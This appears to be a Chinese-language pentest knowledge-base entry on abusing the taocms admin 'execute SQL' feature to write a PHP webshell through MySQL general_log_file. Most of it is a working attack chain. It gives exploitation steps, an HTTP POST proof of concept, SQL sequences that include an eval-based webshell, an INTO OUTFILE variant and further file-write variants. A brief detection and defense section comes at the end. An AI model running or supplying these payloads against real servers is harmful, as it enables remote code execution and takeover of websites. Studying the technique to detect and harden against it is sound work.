---
id: web-php-taocms-sql-exec-general-log-webshell
title: taocms 后台执行 SQL 功能滥用：Sql::excute 执行任意语句 + MySQL general_log_file 写 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: taocms-sql-exec-general-log-file-webshell
aliases:
- taocms 执行 SQL
- Sql::excute
- sqltext
- general_log_file getshell
- MySQL 日志写马
- into outfile 替代
tags:
- php
- taocms
- mysql
- sql-exec
- general-log
- webshell
- arbitrary-sql
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V779
  verified_at: '2026-11-14T19:36:17+08:00'
  notes: 已对照 Sql::excute 代码与两次 POST 抓包（general_log_file 指向 webroot、SELECT phpinfo 执行成功响应）核对，任意 SQL 执行 + general_log 写马流程与原文一致。未验证点：general_log=ON 仅见原文文字，截图只显示 general_log_file 设置；未实际复现；外链图缺失；无 sources/source_url。
---

## 一句话结论

taocms 后台「执行 SQL」功能把管理员提交的 `sqltext` 原样交给数据库执行，权限足够时可通过 `SET GLOBAL general_log=ON; SET GLOBAL general_log_file='<webroot>/x.php'; SELECT '<?php ...?>'` 把 PHP 代码写进 Web 目录，形成 webshell；这是在 `into outfile/dumpfile` 受限时的替代写法。

## 原理

- **任意 SQL 执行**：`include/Model/Sql.php` 的 `excute()` 先取 `$_POST['sqltext']`（仅 `magic2word` 去反斜杠），再 `new Dbclass(SYS_ROOT.DB_NAME)` 并用 `query()` 执行，最后打印查询结果。后台 `action=sql&ctrl=excute` 直接暴露该功能，没有语句类型白名单。
- **文件写入两条路**：
  - `SELECT ... INTO OUTFILE/DUMPFILE '<path>'`：MySQL 5.6.34 之后（以及 `secure_file_priv` 限制）常常不可用，原文明确提到该限制；
  - `general_log`：`SET GLOBAL general_log=ON` 打开通用日志，`SET GLOBAL general_log_file='<绝对路径>'` 指定日志文件，再执行任意查询（如 `SELECT '<?php phpinfo();?>'`），MySQL 会把执行的 SQL 文本追加写入该文件——PHP 代码随日志落盘。
- **为什么能解析**：日志文件按指定路径创建并通过 `SELECT` 语句内容带入 PHP 标签；把路径指向 Web 根下 `.php` 文件即可被 Web 容器执行。原文用绝对路径 `D:/phpsstudy_pro/WWW/www.taocms6.com/taocms-3.0.2/....php` 演示。
- **前置权限**：执行 `SET GLOBAL` 需要 SUPER/SYSTEM_VARIABLES_ADMIN 权限；Web 进程（数据库连接账号）需对目标目录可写。taocms 默认用 root 连接数据库时通常满足。

## 触发条件

- 已登录 taocms 后台管理员会话（`action=sql&ctrl=excute&Submit=...`）。
- 数据库账号具备 `SET GLOBAL` 权限（常见 root/高权限运维账号）。
- MySQL 用户对 Web 根（或可解析目录）有写权限；或能写到 Web 可访问的其他可执行路径。
- `general_log` 未被策略禁用、`secure_file_priv` 不阻断日志路径（general_log 不受 `secure_file_priv` 限制，但受 OS 权限限制）。

## 利用步骤

1. 登录后台，打开「执行 SQL」，确认 `sqltext` 参数与执行结果回显。
2. 打开通用日志并指向 Web 根下新文件：
   `SET GLOBAL general_log = ON;`
   `SET GLOBAL general_log_file = '<webroot>/shell.php';`
3. 触发写入：执行 `SELECT '<?php phpinfo();?>';`（或 `SELECT '<?php @eval($_REQUEST[cmd]);?>';`）。
4. 访问 `http://target/shell.php` 确认执行；随后可关闭/恢复日志：
   `SET GLOBAL general_log = OFF;`
5. 清理：删除写入文件、恢复 `general_log_file` 原值。

## PoC

后台请求（原文抓包形态）：

```http
POST /admin/admin.php HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
Content-Type: application/x-www-form-urlencoded

sqltext=set global general_log_file = 'D:/phpsstudy_pro/WWW/www.taocms6.com/taocms-3.0.2/shell.php';&action=sql&ctrl=excute&Submit=...
```

SQL 语句序列：

```sql
SET GLOBAL general_log = ON;
SET GLOBAL general_log_file = 'D:/phpsstudy_pro/WWW/www.taocms6.com/taocms-3.0.2/shell.php';
SELECT '<?php phpinfo();?>';
```

`into outfile` 可用时的等价写法（原文提到高版本常被限制）：

```sql
SELECT '<?php phpinfo();?>' INTO OUTFILE 'D:/.../shell.php';
```

## 变体与关联

- **变体**：`slow_query_log`/`slow_query_log_file` 同样可写文件；`general_log_file` 指向 `.htaccess`/配置文件可做配置覆盖；`into dumpfile` 用于写二进制。
- **变体**：不依赖 taocms，任何暴露任意 SQL 执行的后台/调试接口都可套用该写文件链。
- **关联**：[[cloud-container-mysql-host-outfile-webshell-pivot]] 与 [[pentest-initial-access-mysql-outfile-webshell]]（outfile 写马与数据库直连场景）、[[web-generic-sqli-360webscan-stacked-outfile-webshell]]（堆叠注入 + outfile 写马）、[[web-php-taocms-config-write-safeword-quote-escape-getshell]]（同系统的配置写入 getshell 路）。
- **边界**：数据库账号无 SUPER、`general_log` 已被强制关闭、目标目录不可写或不可被 Web 解析时失效；`general_log` 会持续记录后续 SQL，可能污染应用日志，利用后应关闭并恢复。

## 检测与防御

- **防御**：删除/禁用后台「执行 SQL」功能，或只允许 SELECT 白名单；数据库账号降权，禁止 SUPER 与 FILE；`secure_file_priv` 限制导入导出目录。
- **加固**：Web 根不可被数据库用户写入；监控 `general_log`/`slow_query_log` 的状态与路径变更；对后台 SQL 执行做审计与二次确认。
- **检测**：`SET GLOBAL general_log` / `general_log_file` 变更（MySQL general log 审计、performance_schema）；Web 根出现内容为 SQL 语句/日志格式的新 PHP 文件；后台账号执行非查询语句；数据库日志文件路径指向 Web 目录。
